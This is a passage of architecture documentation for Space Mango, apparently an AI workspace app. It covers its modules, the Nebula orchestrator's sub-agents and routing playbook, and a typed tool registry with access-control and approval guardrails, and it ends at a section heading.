| **`@space-mango/spec`** `[IMPLEMENTED]` | `packages/space-spec/src/{index.ts,space-document.ts,block-registry.ts,compact-blueprint.ts,formula.ts}` (re-exported at `src/v3/index.ts`) | Canonical `SpaceDocument / AppSpec v3.1–v4.0`, `AppSpecDiff` additive patcher, Typed Block Registry (`defineBlock` + `generatePrunedBlockCatalog` `<= 2,400` chars), `CompactBlueprintSchema` + `expandCompactBlueprint` + `summarizeSpaceOutline` (`<= 1,200` chars), zero-eval recursive-descent `formula.ts` (`validateFormulaSyntax`, `evaluateFormula`), `SpaceActionStep`, `SpaceQueryConnectorSource`, Approval Predicate AST, and `sanitizeDocumentForRemix`. | Pure ESM/TS package (`zod` only); zero DB, network, or UI runtime dependencies. |
| **`modules/auth`** | `apps/fluid-workspace/supabase-auth.js`, `modules/v3/auth-bridge.js` | Supabase JWT verification, tenant/actor extraction, `/s/:token` → HttpOnly scoped cookie exchange. | Stateless middleware; swappable auth provider. |
| **`modules/intent-gate`** `[IMPLEMENTED]` | `apps/fluid-workspace/modules/v3/intent-gate.js` | 3-Zone Build vs. Non-Build Intent Gate (`classifyChatBuildIntent`): `<1ms` Zone 0 hard disqualifiers (`non_build`), `reuse_existing` & `explicit_evolve`, `<1ms` Zone 1 `explicit_build` fast-path, and `<=250ms` `<=150`-token Hydrogen (`ThinkingLevel.LOW`) Zone 2 semantic router + 1-click `"Shape into a Space"` `action_card` (`offer_space_card`). | Pure stateless classifier; decoupled from HTTP transport and LLM stream state. |
| **`modules/nebula`** | `apps/fluid-workspace/modules/v3/nebula-orchestrator.js` | Non-blocking conversational Orchestrator (Vercel AI SDK multi-turn SSE stream), 3-Zone Intent Gate integration, `recallUnifiedContext` bi-temporal + dual-grant memory injection, `<50ms` async Sub-Agent dispatch, mid-chat Space/Context awareness, message reactions & threaded replies. | Owns `nebula_threads`, `nebula_messages`, `ai_usage_ledger`. |
| **V3 database pool ownership** | `apps/fluid-workspace/modules/v3/ephemeral-store.js`, `subagent-runtime.js`; `src/db/index.ts` | Telemetry and ephemeral stores use the process Cloud SQL pool when configured. URL fallback pools are shared by database URL and capped at five connections per process. | Injected store pools take precedence; fallback pools remain process local. |
| **`modules/subagents`** | `apps/fluid-workspace/modules/v3/subagent-runtime.js`, `builder.js`, `codemode.js` | Durable async Sub-Agent runtime + Two-Stage Low-Token Builder (`synthesizeSpaceFast`: Stage A `ui_compile` with `generatePrunedBlockCatalog`, `CompactBlueprint`, 1-shot Zod repair, recursive `children[]` container normalization, and `emitPetriLayoutInit` `layout_init` SSE; Stage B `data_hydrate` starter rows + `emitPetriStageBPatch` `block_patch` SSE; `summarizeSpaceOutline` `<= 1,200`-char `AppSpecDiff`), immutable `ContextSnapshot`, lease & cancellation, and **`@ai-sdk/code-mode` QuickJS Sandbox**. | Independently extractable worker/queue module; owns `v3_subagent_jobs` and communicates via Space/Resource contracts. |
| **`modules/spaces`** | `apps/fluid-workspace/modules/v3/postgres-store.js`, `store/space-sharing.js`, `router.js` | Spaces, immutable `space_revisions`, Draft → Publish → Rollback, `user_desk_state`, per-Card ACL filtering, populated `/s/:token` previews (`resolveShareToken`), non-revoking share links (`revokeExisting = false` default), and full `v4.0` Viral Remix (`remixFromShareToken` preserving `docs`/`actions`/`aiTasks`/`version: '4.0'` + optional `includeStarterRecords`). | Owns `spaces`, `space_revisions`, `space_members`, `card_permissions`, `share_links`, `user_desk_state`. |
| **`modules/query-connector`** `[IMPLEMENTED]` | `apps/fluid-workspace/modules/v3/tools/query-connector.js`, `router.js` (`/queries/:queryId/sync`) | Unified 13 OAuth connector dispatch (`execQueryConnector`, `DEFAULT_CONNECTOR_OPERATIONS`, `applyFieldMap`, `normalizeConnectorItems`, `capOutputTo4KiB`), read-only write-intent guard (`WRITE_REQUIRES_PROPOSE_ACTION`), `$0`-token `POST /api/v3/spaces/:spaceId/queries/:queryId/sync` with 3s SLA `AbortController` + `STATE_DELTA` (`query_sync`), and `createConnectorPoolComputeRunner` wiring `ReadOnlyConnectorRunner` into Petri `data_hydrate`. | Caller-principal scoped; zero shared owner credential leakage. |
| **`modules/resources`** | `apps/fluid-workspace/modules/v3/postgres-store.js` | Deterministic `$0-LLM` entity CRUD, **Living Docs CRUD (`space_docs` with ProseMirror JSON + `markdown_cache` + optimistic lock)**, `<1ms` Approval AST, reactions, CSV export. | Owns `space_entities`, `space_records`, `space_docs`, `card_reactions`. |
| **`modules/tasks`** | `apps/fluid-workspace/modules/v3/postgres-store.js`, `resources/ai-task-runtime.js` | Postgres `tasks` state machine for Approval AST waits, Code Mode write proposals, and bounded `aiTasks` executions (separate from `v3_subagent_jobs` owned by `modules/subagents`). | Owns `tasks`, `audit_logs`. |
| **`modules/memory`** | `apps/fluid-workspace/modules/v3/memory.js` | **Temporal Hybrid Memory in Postgres 17**: `memory_episodes` (`tsvector` search + bi-temporal `valid_from/valid_to/superseded_by_id`; `pgvector` HNSW deferred per `V41-09`) + `memory_edges` (1–2 hop recursive CTE traversal), user inspect/forget UI, and dormant `context-gateway.js` outbox. | Owns `memory_episodes`, `memory_edges`; zero external DB required. |
| **`apps/space-mango-web`** | `apps/space-mango-web/src/features/v3-desk/` | Zero-chrome `SpaceDesk`, Minimized Living Tiles, Calm Navigable Cards, **Tiptap Living Docs**, `NebulaMessageBlocks`, `BlockRenderer` + shadcn/ui + TanStack Table + Recharts, 3-tier icons, 3-level nested CSS tokens, Supabase Realtime. | Pure SPA consuming `/api/v3/*` and Supabase Auth/Realtime. |
| **`modules/nebula-tools`** `[IMPLEMENTED]` | `apps/fluid-workspace/modules/v3/nebula-tools.js` | 11 Zod v4 tool definitions for Vercel AI SDK `streamText` + deterministic `action_card`/`question_card` decision executor (`POST /api/v3/nebula/decisions`). | Decoupled from HTTP transport & SSE serialization; testable standalone. |
| **`modules/widget-synthesizer`** `[IMPLEMENTED]` | `apps/fluid-workspace/modules/v3/widget-synthesizer.js` | Generates and statically validates Tier-B `custom-widget` HTML/CSS/JS bundles (`<= 96 KiB`, zero banned network/storage/`eval` APIs, injects host boot shim for `window.__spaceMango`). | Extractable standalone service; zero DB coupling. |
| **`modules/card-portability`** `[IMPLEMENTED]` | `apps/fluid-workspace/modules/v3/card-portability.js` | Cross-Space Move Card, Copy Card (`includeData: true | false` with entity/field/query ID remapping), and user-scoped Home Desk Pins (`home_pins`). | Communicates strictly via store contracts; owns `home_pins`. |
| **`modules/polls`** `[IMPLEMENTED]` | `apps/fluid-workspace/modules/v3/poll-service.js` | `$0-LLM` multi-user poll creation, atomic vote/retract, anonymous/public modes, and poll closure. | Owns `space_polls` and `space_poll_votes`. |
| **`v3-desk/NebulaMessageBlocks`** `[IMPLEMENTED]` | `apps/space-mango-web/src/features/v3-desk/NebulaMessageBlocks.tsx` | Renders typed `blocks[]` (`text`, `tool_use`, `tool_result`, clickable `action_card`, `question_card`, live `build_card` with Open/Cancel/Retry, inline `poll_card`) + Stop/Retry turn controls. | Pure UI component bound to V4 message block union. |
| **`v3-desk/CustomWidgetFrame` & `PopoutCardPage`** `[IMPLEMENTED]` | `apps/space-mango-web/src/features/v3-desk/{CustomWidgetFrame.tsx,widget-bridge.ts,RowDetailDrawer.tsx,HomePinsTray.tsx,PopoutCardPage.tsx}` | Hardened sandboxed `<iframe>` runner, private `MessageChannel` RPC bridge, zero-flash `VEIL_CSS` reveal, `ResizeObserver` height sync, host confirmation modal for `requestAction`, Row Detail slide-over drawer, Home Pins tray, and standalone `/popout/:spaceId/:cardId` route. | Strictly isolated UI modules consuming `/api/v3/*` & Supabase Realtime. |
| **`v3-desk/actionRunner`, Actionable Blocks & `ShareSheet`** `[IMPLEMENTED]` | `apps/space-mango-web/src/features/v3-desk/{desk/actionRunner.ts,desk/ShareSheet.tsx,blocks/checklist/index.tsx,blocks/quick-log/index.tsx,blocks/chart/index.tsx,blocks/kanban/index.tsx}` | `$0`-token deterministic action runner (`executeDeterministicAction`: `set_fields`, `increment_field`, `create_record`, `navigate_card`, `sync_connector`), DB-persistent `ChecklistBlock`, 1-tap `QuickLogBlock` presets, `ChartBlock` `aggregate` (`sum`/`count`/`avg`/`min`/`max`) + `dateBucket` (`none`/`day`/`week`/`month`), `KanbanBoardBlock` HTML5 drag-and-drop + inline `+ Add`, and `ShareSheet` per-Card `editor`/`member`/`viewer` ACLs + `includeSampleData` Remix toggle. | Pure UI / client runner consuming `@space-mango/spec` and `/api/v3/*`. |
| **`@space-mango/petri-kernel`** `[IMPLEMENTED]` | `packages/petri-kernel/src/{contracts.ts,interfaces.ts,scheduler.ts,lanes.ts,providers-default.ts,index.ts}` | Deterministic Petri Net kernel: Zod token contracts (`MAX_TOKEN_BYTES = 16_384`), `193`-line lease-fenced `scheduler.ts` (`claimTransition`, `commitToken`, `checkJoin`, `executeTransition`, `sweepExpiredTransitions`), `L0_Dispatch` + 5 Agentic Lanes, `ContextDiscovery` gate, parallel `SPACE_BUILD` join (`ui_compile` + `data_hydrate` → `join_commit`), 3s connector SLA, and 4 Future-Tier Seam interfaces + Stage 1 defaults. | Pure ESM/TS package (`zod` only); zero HTTP, React, or DB driver imports. |
| **`modules/petri-runtime`** `[IMPLEMENTED]` | `apps/fluid-workspace/modules/petri-runtime/{router-petri.js,pg-fanout.js,store-adapter.js}` | Cloud Run AG-UI SSE transport (`GET /api/v3/spaces/:spaceId/stream`, `POST /api/v3/spaces/:spaceId/command`), 1-row ACL SQL + generation-fenced LRU `aclCache`, SSE `'drain'` backpressure (`writeSseFrame`), single-connection `PgNotifyFanout` (`LISTEN space_events`) + pluggable sharded `EventFanoutProvider` (`createEventFanout`), `createPetriStoreAdapter` (Cloud SQL `pg.Pool`, 7-day `pruneOldSpaceEvents`), and `createBridgedPetriStore` ACL bridge. | Decoupled from kernel scheduling; communicates strictly via `PetriStoreAdapter` & seam interfaces. |
| **`apps/fluid-workspace/worker.js`** `[IMPLEMENTED]` | `apps/fluid-workspace/worker.js` | Separately runnable Cloud Run worker (`npm run worker`) hosting `startNebulaWorkerLoop` and `startPetriWorkerLoop` across `['interactive', 'build', 'compute_paid', 'ontology_paid']`, woken by `PgNotifyFanout` plus 1s fallback poll/sweep timers and 60s `pruneOldSpaceEvents` retention sweeper (`PETRI_EVENT_RETENTION_MS`, 7-day default). | Shares `@space-mango/petri-kernel` & `store-adapter.js`; scales independently from API pods. |
| **`@space-mango/lite-ontology`** `[IMPLEMENTED]` | `packages/lite-ontology/src/{contracts.ts,engine.ts,profiler.ts,index.ts}` | Universal Zero-Touch Auto-Ontology: `165`-line TypeScript engine (`createLiteOntologyEngine`, `<= 200` LOC budget), Zod contracts, `ingestSpaceProfile`, Jaccard value-overlap cross-Space join discovery (`overlap`), `autoDraftSemanticEnrichment`, `recordBehavioralJoinUsage`, `draft -> validated -> certified` metric conflict lifecycle, `checkAnswerable(question)` anti-hallucination gate (`<= 800`-char `compactSubgraphPrompt`), and lossless OSI YAML/JSON export/import (`exportPortableOntologyYaml`, `importPortableOntologyYaml`). | Pure ESM/TS package (`zod` only); zero DB, network, or React dependencies. |
| **`modules/ontology-runtime`** `[IMPLEMENTED]` | `apps/fluid-workspace/modules/ontology-runtime/auto-ontology.js` | Runtime bridge (`getOrCreateAutoOntology`) wiring `@space-mango/lite-ontology` into Space builds, record writes, and connector syncs (`onSpaceCreatedOrUpdated`, `onRecordsMutated`), `discoverTurnContext` (`<= 600`-char `canonicalBuilderHint` + `<= 800`-char `compactSubgraphPrompt`), `OntologyProvider.resolveContext` (`InterruptCard` on competing metrics), ReBAC + `nebula_context_grants` filtering (`allowedSpaces`), and enterprise-gated `importNvidiaAutoOntologyBatch`. | Owns `ontology_links`, `ontology_actions`, and `asset_catalog` ontology rows; decoupled from HTTP routes. |

### 3.1 Petri Kernel Future-Tier Seam Interfaces (`packages/petri-kernel/src/interfaces.ts`) `[IMPLEMENTED]`

All external governance, semantic discovery, compute hydration, and monetization capabilities sit behind 4 typed TypeScript interfaces so Stage 2 and Stage 3 enterprise engines plug in without rewriting kernel scheduling or transport routes:

| Seam Interface | Stage 1 Default (`providers-default.ts`) | Paid / Enterprise Target | Responsibility & Boundary |
|---|---|---|---|
| **`OntologyProvider`** | `CatalogOntologyProvider` | **Stage 3 Paid: NVIDIA Auto Ontology** (`ontology_paid` lane, `nvidia_auto_ontology` flag) | `resolveContext(input)` resolves `asset_catalog`, `board_lineage`, and Space/Card ReBAC into `ContextBundle`, or emits `InterruptCard` (`competing_definitions`) when active definitions collide on `competingGroupKey`. |
| **`ComputeRunner`** | `ReadOnlyConnectorRunner` (`3000ms` SLA) | **Stage 2 Paid: Serverless Agent Notebooks** via gVisor + DuckDB/Polars (`compute_paid` lane, `serverless_notebooks` flag) | `hydrateBlock(input)` runs sandboxed/connector hydration for a target block and returns a CAS-versioned `BlockPatch` (with optional out-of-band `ArtifactPointer` `dataRef`) or plain-English `BlockErrorPatch`. |
| **`AuthzProvider`** | `PostgresRebacAuthzProvider` | **OpenFGA** (future external ReBAC engine) | `authorizeSpaceRead`, `filterBlocksForRecipient`, `filterEventForRecipient`, and `authorizeAdminAction` enforce dynamic Space membership, `card_permissions`, and `nebula_context_grants` on snapshots, SSE drains, queries, and mutations. |
| **`EntitlementGate`** | `DefaultEntitlementGate` (backed by `tenant_entitlements`) | Plan-tier billing & compute budget metering | `checkFeature(tenantId, actorId, feature)` enforces `core_spaces`, `serverless_notebooks` (`pro`/`enterprise`), and `nvidia_auto_ontology` (`enterprise`) before compute/ontology spend, emitting `UPGRADE_REQUIRED` when blocked. |

---

## 4. Agent Registry & Deep Async Orchestration Runtime Review

### 4.1 Lean Agent & Tool Registry (1 Orchestrator + 2 Async Sub-Agents + Direct Tools)

> **Anti-Inflation Rule:** Only capabilities requiring multi-second autonomous synthesis or sandboxed script execution are **Sub-Agents**. Everything else is a **direct deterministic tool call (`$0 LLM`)** or a **single-shot structured function**.

| Component | Classification | Celestial Icon | Execution Mode | Stack & Default Model | Inputs → Outputs | Guardrails & Cost Control |
|---|---|---|---|---|---|---|
| **1. Nebula** | **Primary Orchestrator Agent** | `nebula.svg` | Fast Sync Stream (`<1.5s` TTFT) — NEVER blocks | Vercel AI SDK (`streamText`) → OpenRouter (`nvidia/nemotron-3.5-super-vl:free`) | Thread + `Viewing: <Space/Card>` + `runningJobs[]` + Temporal Memory → Streaming reply, direct tool calls, or `<50ms` async Sub-Agent dispatch | Strict actor ACLs; personal threads isolated from View Together; metered in `ai_usage_ledger`. |
| **2. Space & Card Builder** | **Async Sub-Agent** | `constellation.svg` | Async Background Job (`waitUntil` + Realtime push) | Vercel AI SDK (`generateObject`) → OpenRouter (`FLUID_BUILDER_MODEL` / `FLUID_AGENT_MODEL`) | Immutable `ContextSnapshot` + user goal + `AppSpec v1` → Validated `AppSpec v3.5` OR `AppSpecDiff (v1 → v2)` OR Living Doc patch | Zero hardcoded categories; additive-only schema; optimistic `baseRevisionNumber` conflict check; user-cancellable. |
| **3. Code Mode Analyst** | **Async Sub-Agent** | `spiral-galaxy.svg` | Async Background Job (`waitUntil` + Realtime push) | Vercel AI SDK Core Code Mode (`@ai-sdk/code-mode` on Node 22+ QuickJS) | Immutable `ContextSnapshot` + analytical question + scoped read tools (Entities, Living Docs, 13 Connectors/MCP) → `{ title, summary, openui }` or `awaiting_approval` write proposal | Isolated QuickJS (zero network/FS/secrets); strict timeout/row cap; **code never shown in UI**. |
| **4. Switch Space / Open / Minimize Card** | **Direct Tool Call (`$0 LLM`)** | `binary-planets.svg` | Instant Synchronous (`<10ms`) | Host `user_desk_state` API | Target Space/Card ID → Updates `activeSpaceId`, `openCardIds`, `minimizedCardIds`, `activeViewMap` | Enforces `card_permissions` server-side. |
| **5. Connectors & MCP Bridge** | **Direct Tool Call** | `orbiting-satellite.svg` | Direct API / Inside Code Mode | `connectors/registry.js` (13 adapters) + MCP SDK | Caller's encrypted credentials + connector op → Read result OR explicit confirmation proposal (`awaiting_approval`) | Per-actor credentials only; writes always require explicit confirmation. |
| **6. Approval Guard** | **Deterministic Engine (`$0 LLM`)** | `solar-eclipse.svg` | Synchronous (`<1ms` in TX) | `evaluateApprovalPredicate` AST | Record/write payload + `approvalRules[]` → Commit or route to Cross-Space Owner Inbox | Zero LLM, zero `eval`. |
| **7. Bounded AI Button** | **1-Shot Function (Not an Agent)** | `shooting-star.svg` | Explicit Click Only | `resources/ai-task-runtime.js` (`generateObject`) | Declared `aiTasks[taskId]` input (+ optional image <=3 MiB) → AJV-validated JSON | Never runs silently; enforces `maxCostMicrocents` & daily quota. |
| **8. Memory Extractor** | **Post-Turn Background Function** | `star-cluster.svg` | Post-Turn Async (only when preference/correction detected) | Single-shot `generateObject` → Postgres `memory_episodes` + `memory_edges` | User-only turns → Upserts active episode, closes superseded row (`valid_to`, `superseded_by_id`), writes 1–2 hop edges | Non-blocking; PII/secret regex stripped; inspectable & deletable. |

### 4.2 Deep Agentic Runtime Review: Space Switching, Context Isolation, Concurrent Builds & Recovery

`modules/v3/subagent-runtime.js` enforces **6 hard runtime invariants**:
1. **Non-Blocking Dispatch (`<50ms` Handoff)**: Nebula writes a `tasks` row (`status = 'running'`, `progress_stage = 'planning'`, `agent_icon = 'constellation'`, `context_snapshot`, `lease_expires_at = now + 90s`), kicks off `waitUntil(runSubAgentJob(taskId))`, and replies immediately so the user keeps chatting or using Cards without blocking.
2. **Immutable `ContextSnapshot` (Zero Cross-Space Bleed)**: Each Sub-Agent operates strictly against `{ actorId, tenantId, originSpaceId, originRevisionNumber, originOpenCardIds, allowedCardIds, actorRole, recalledMemory }` captured at dispatch. Switching from Space A → Space B mid-build never corrupts Space B; Space A completes quietly and surfaces a 1-click **Open** pill.
3. **Live Mid-Chat Space Switching & Running-Job Awareness**: Switching Spaces top-left keeps personal Chat open, stamps `activeSpaceId` + `openCardIds` on `nebula_messages`, and injects `runningJobs[]` into Nebula's system prompt so users can ask *"How's my Goa build going?"* from any Space.
4. **Queued Follow-Ups & Conflict-Safe Optimistic Diffing**: Refining Space A while Space A is still building chains via `depends_on_task_id` to run as `AppSpecDiff (v1 → v2)` right after `v1` commits. If a teammate advanced the head revision concurrently, the patch stages safely as a non-destructive `draft` (`Update team | Undo`).
5. **Cancellation, Timeout Leases & Idempotent Retry**: Every running job pill supports **Cancel** (`POST /api/v3/tasks/:taskId/cancel` → `AbortSignal`), and expired `lease_expires_at` jobs expose 1-click idempotent **Retry**.
6. **Least-Privilege Sub-Agent Ceiling**: Sub-Agents never exceed the dispatching user's `space_members.role` and `card_permissions` (enforced in SQL RLS + API).

### 4.3 Nebula Use-Case & Routing Playbook (All 14 Cases Nebula Must Handle)

Every user message to Nebula is routed deterministically across **Nebula Direct Chat**, **Direct `$0-LLM` Tools**, **2 Async Sub-Agents** (`Builder`, `Code Mode Analyst`), or **Single-Shot Post-Turn Memory** according to this contract:

| # | Scenario / User Intent | Route & Latency Target | Exact Behavior & UI Feedback | Security / Edge-Case Guardrail |
|---|---|---|---|---|
| **1** | **Day-0 Broad or Ambiguous Goal** *(e.g. "I'm moving to Goa and want to feel rejuvenated")* | **Nebula Direct Chat** (`streamText`, `<1.5s`) | Asks **1–2 warm, short clarifying questions** (max 2 sentences — never a wall of text) before triggering a build. | Never fabricates assumptions silently when a key scope choice is missing. |
| **2** | **Clear New Space Creation** *(e.g. "Build my Goa Home Base for settling in and wellbeing")* | **Nebula → Async Builder Sub-Agent** (`constellation.svg`, `<50ms` dispatch) | Immediately replies *"Building your Goa Home Base now — keep chatting or switch Spaces anytime."* Live **Minimized Shaping Tile** appears; Supabase Realtime flips tile to **Ready** (`Open` pill or auto-open from Day-0). | Zero hardcoded categories; selects valid icon from 100-icon catalog & 3-level nested theme. |
| **3** | **Evolving an Existing Space (`AppSpec v1 → v2` Diff)** *(e.g. "Add a Facilities tab and a due date column")* | **Nebula → Async Builder Sub-Agent** (`AppSpecDiff`, additive-only) | Checks `shape` permission first. Commits directly on solo Spaces, or stages as **`draft`** (`Update team \| Undo`) when Space has teammates. | Zero `drop_field` / `drop_entity` ops — 100% of Postgres records preserved. |
| **4** | **Follow-Up Refinement While a Build Is Still Running** *(e.g. "Also add a local cafes Notes doc" mid-build)* | **Nebula → Queued Builder Sub-Agent** (`depends_on_task_id`) | Chains cleanly behind the running `v1` job so `v1 → v2` diff runs automatically the moment `v1` commits; confirms immediately in Chat. | Prevents race conditions and lost edits. |
| **5** | **Living Doc Co-Editing & Summarization** *(e.g. "Summarize my house guide" or "Draft a packing checklist in Notes")* | **Direct Read (`markdown_cache`)** or **Async Builder Doc Patch** | Reads `markdown_cache` directly for instant Q&A; for Doc edits, surfaces a reviewable **`Apply \| Undo`** patch banner inside the Tiptap Living Doc Card. | Nebula **never** silently overwrites human-written Doc content; checks `record_version`. |
| **6** | **Quick Data Entry via Chat** *(e.g. "Log Alphonso Mangoes qty 24 expiring Friday")* | **Direct Tool Call (`record.create`, `<100ms`, `$0` extra LLM)** | Validates against entity schema + `<1ms` Approval AST (`solar-eclipse.svg`). Saves immediately with inline chip OR routes to Cross-Space Owner Approval Inbox. | Enforces `use` Card ACL & optimistic version locking server-side. |
| **7** | **Navigation, Minimize / Expand & Mid-Chat Space Switching** *(e.g. "Switch to Grocery Store", "Minimize Goa Home Base")* | **Direct Tool Call (`user_desk_state`, `<10ms`, `$0` extra LLM)** | Switches Space, expands/minimizes Living Tiles, or opens a Card view while keeping personal `Chat` open and updating the `Viewing: <Space / Card>` chip. | Enforces `card_permissions`; never opens unauthorized Cards. |
| **8** | **Cross-Space Running Job Check & Cancellation** *(e.g. "How's my Goa build going?" or "Cancel that report" while in another Space)* | **Nebula reads `runningJobs[]`** / **Direct `tasks.cancel` Tool** | Reports live status of background Sub-Agents across Spaces without losing current Space context; `Cancel` triggers `AbortSignal` before commit. | Immutable `ContextSnapshot` guarantees zero cross-Space context bleed. |
| **9** | **Multi-Entity Analytics, Reports & Cross-Space Insights** *(e.g. "Chart weekly spend vs expiring items")* | **Nebula → Async Code Mode Analyst Sub-Agent** (`spiral-galaxy.svg`, `@ai-sdk/code-mode` QuickJS) | Executes isolated JS over caller-scoped read tools; returns interactive **typed Space Blocks** (`metric-row`, `chart`, `table`) inline in Chat with 1-click **"Pin as Card"**. | Zero raw network/FS/secrets in QuickJS; **code never shown in consumer UI**. |
| **10** | **Connected Tools & Cross-Space Data Bridges** *(e.g. "Check Google Calendar tomorrow and add prep tasks to Goa Home Base")* | **Direct Connector Tool** (`orbiting-satellite.svg`) or **Code Mode Read** + Approval Proposal | Reads authorized connector data cleanly; any external write or cross-Space data transfer creates a reviewable **confirmation proposal** (`awaiting_approval`). | Per-actor encrypted OAuth credentials only; never borrows owner tokens. |
| **11** | **Unauthorized / Restricted Requests** *(e.g. Team member asks "Show me Owner Profit & Margin" or "Change the layout")* | **Server-Side ACL + RLS Guard (`403`)** | Unauthorized Cards/Entities are stripped before Nebula's prompt is even constructed; Nebula replies calmly with what the user *does* have access to. | Defense-in-depth: never relies on prompt instructions alone. |
| **12** | **Sharing, Role Permissions & 1-Click Remix Setup** *(e.g. "Let Ravi log stock without seeing margins, and give me a remixable link")* | **Direct Tool Call (`permissions.update` / `share_links.create`)** | Updates Card role ACLs or mints a SHA-256 hashed `/s/:token` link and renders an inline Share Card with Copy & Revoke controls right in Chat. | Only `owner` / `editor` can shape sharing; owner-private Cards & rows auto-stripped from links/remixes. |
| **13** | **Memory Preferences, Corrections & Forgetting** *(e.g. "Prefer metric units", later "I eat fish now", or "Forget my diet")* | **Post-Turn Memory Extractor (`star-cluster.svg`)** / **Direct `memory.forget` Tool** | Upserts active episode in `memory_episodes`, closes superseded facts (`valid_to = now()`, `superseded_by_id`), updates `memory_edges`, or hard-deletes on forget. | PII/secret regex stripped; memory is context only, never authorization. |
| **14** | **Social Encouragement, Everyday Chat & Degraded Fallback** *(e.g. "Finished my morning check-in!" OR provider timeout)* | **Nebula Direct Chat** (`golden-star.svg`) / Graceful Fallback | Responds with warm human encouragement (or triggers Companion cheer) without spinning up heavy tools; on provider rate-limit/timeout shows calm plain-English notice + 1-click **Retry**. | Never leaks raw error codes (`INVALID_MESSAGE_CONTENT`, stack traces) or fabricated health/ML claims. |

### 4.4 Development Subagent Cost Policy
- **Product Architect (Lead Model)**: Owns architecture, `MASTER_DOCUMENTATION.md`, schemas, security boundaries, DB design, final integration review, and live verification.
- **Scoped Dev Subagents (`flash` / `flash_lite`)**: Execute tightly-scoped vertical implementation slices against locked contracts to prevent token ballooning while the Architect owns final correctness.

### 4.5 Space Mango V4.0 Multi-Turn Tool-Calling Runtime & Typed Tool Registry `[IMPLEMENTED]`

To eliminate the single-turn regex amnesia observed in V3.9 (where typos like `"make me home renovation all"` missed regex dispatch and a follow-up `"yes"` had zero conversation memory), V4.0 replaces `nebula-orchestrator.js`'s 14-case regex waterfall with **multi-turn Vercel AI SDK native tool calling** modeled on Wabi's structured turn/block lifecycle.

#### A. 6 Non-Negotiable Multi-Turn & Anti-Amnesia Invariants
1. **20-Turn Durable Context Hydration**: Every call to `runNebulaTurn` loads the last `20` persisted turns for `threadId` from `nebula_messages` (including summarized `tool_use`, `tool_result`, and pending/resolved `action_card` decisions in `blocks_json`) into Vercel AI SDK `messages[]` before invoking `streamText({ model, system, messages, tools, stopWhen: stepCountIs(5), abortSignal })`.
2. **Retire English Regex Intent Matching**: Zero brittle regex waterfalls on `userText`. Minor typos (`"all"` for `"app"`, `"schdule"`, short confirmations like `"yes"`, `"ok"`, `"do that"`) resolve naturally through LLM tool calling over full conversation history.
3. **Strict Context Separation (`ACTIVE_DESK_CONTEXT` vs. `INTENT_ROUTING_POLICY`)**: The system prompt cleanly separates *"Currently open Space/Card on screen"* from *"User intent to create a brand-new Space vs. edit the current Space."* Asking to create a Home Renovation Space while viewing Baby Vaccine Tracker always routes to `create_space`, never conflating the two Spaces.
4. **Dual-Path Decision Resolution (Click OR Reply)**: When Nebula emits a clickable `action_card` or `question_card` with `confirmationToken` bound to `toolUseId`, clicking the button calls `POST /api/v3/nebula/decisions` (`<50ms` deterministic execution), while typing `"yes"` / `"the second one"` resolves against the pending `action_card` / `question_card` in thread history cleanly (atomic idempotent `decision` prevents double execution).
5. **Async Widget Sub-Agent (`widget_subagent`)**: Alongside `builder_subagent` and `codemode_subagent`, `subagent-runtime.js` gains `kind: 'widget_subagent'` (`constellation.svg`) executed via `waitUntil()` with the same immutable `ContextSnapshot`, `AbortSignal` cancellation, and lease recovery invariants.
6. **Turn Stop & Offline/Timeout Recovery**: Active turns register an `AbortController` keyed by `turnId` (`POST /api/v3/nebula/turns/:turnId/stop`) and record clean terminal `status` (`completed | cancelled | failed`) so UI Retry never duplicates turns when reusing `clientId`.

#### B. Complete 11-Tool Nebula Registry (`modules/nebula-tools.js`)

| # | Tool Name | Version | Execution Mode | Zod v4 Input Summary | Emitted Block / Output | Security & ACL Guard |
|---|---|---|---|---|---|---|
| **1** | `create_space` | `v4.0` | Async `builder_subagent` (`<50ms`) | `{ goal, suggestedName?, suggestedIcon?, theme?, starterNeeds[] }` | `build_card` (`status: 'building'`, `taskId`, Cancel) | Creates Space owned by caller; zero cross-tenant writes. |
| **2** | `evolve_space` | `v4.0` | Async `builder_subagent` (`AppSpecDiff`) | `{ spaceId, changeRequest, targetCardId?, dependsOnTaskId? }` | `build_card` (`status: 'building'`, draft/live) | Enforces `owner`/`editor` (`shape`) ACL on target Space/Card. |
| **3** | `create_custom_widget` | `v4.0` | Async `widget_subagent` (`waitUntil`) | `{ spaceId, cardId?, title, widgetPrompt, boundEntityIds[], capabilities[] }` | `build_card` + Tier-B `custom-widget` block | Enforces `shape` ACL; static HTML/JS security validator rejects network/storage/`eval`. |
| **4** | `upsert_records` | `v4.0` | Sync `$0-LLM` CRUD (`<100ms`) | `{ spaceId, entityId, operation: 'create'|'update'|'delete', recordId?, values }` | `tool_result` + inline updated record pill or Approval link | Enforces `use` Card ACL, schema types, `<1ms` Approval AST. |
| **5** | `query_records` | `v4.0` | Sync query OR Async `codemode_subagent` | `{ spaceId, entityId?, question, mode: 'quick_query'|'codemode_analysis' }` | Inline summary / chart / table blocks or `build_card` | Strips unauthorized Entities/Cards before read; QuickJS sandboxed. |
| **6** | `edit_living_doc` | `v4.0` | Sync read OR reviewable Doc Patch | `{ spaceId, docId, mode: 'summarize'|'propose_patch', patchMarkdown? }` | Answer in Chat OR reviewable `Apply \| Undo` Doc banner | Never silently overwrites `space_docs`; checks `record_version`. |
| **7** | `create_poll` | `v4.0` | Sync `$0-LLM` (`modules/polls`) | `{ spaceId, cardId?, question, options[], allowMultiple?, anonymous? }` | `poll_card` in Chat &/or `poll` block in Space Card | Enforces `use`/`shape` ACL in Space; option list bounded (`2..10`). |
| **8** | `propose_action` | `v4.0` | Sync Confirmation Emitter | `{ title, description, confirmLabel, cancelLabel?, actionKind, actionPayload }` | Clickable `action_card` (`confirmationToken`, pending state) | Binds token to `toolUseId` & `userId`; 1-time idempotent execution. |
| **9** | `ask_clarification` | `v4.0` | Sync Multi-Choice Emitter | `{ question, choices: [{ id, label, description?, nextTool? }], allowFreeText? }` | Clickable `question_card` with 2–4 option chips | Prevents ambiguous builds without blocking Chat flow. |
| **10** | `manage_desk` | `v4.0` | Sync `$0-LLM` Desk Control | `{ action: 'switch_space'|'open_card'|'minimize_card'|'hide_card'|'set_theme'|'move_card'|'copy_card'|'pin_home', targetIds... }` | `tool_result` + updated `DeskState` / `home_pins` | Enforces target `card_permissions` & Space membership. |
| **11** | `manage_jobs` | `v4.0` | Sync Job Control | `{ action: 'list'|'cancel'|'retry', taskId? }` | Live status summary or cancelled/restarted `build_card` | Scoped strictly to `user_id = caller.uuid`. |

#### C. Resumable Turn & Stream Contract
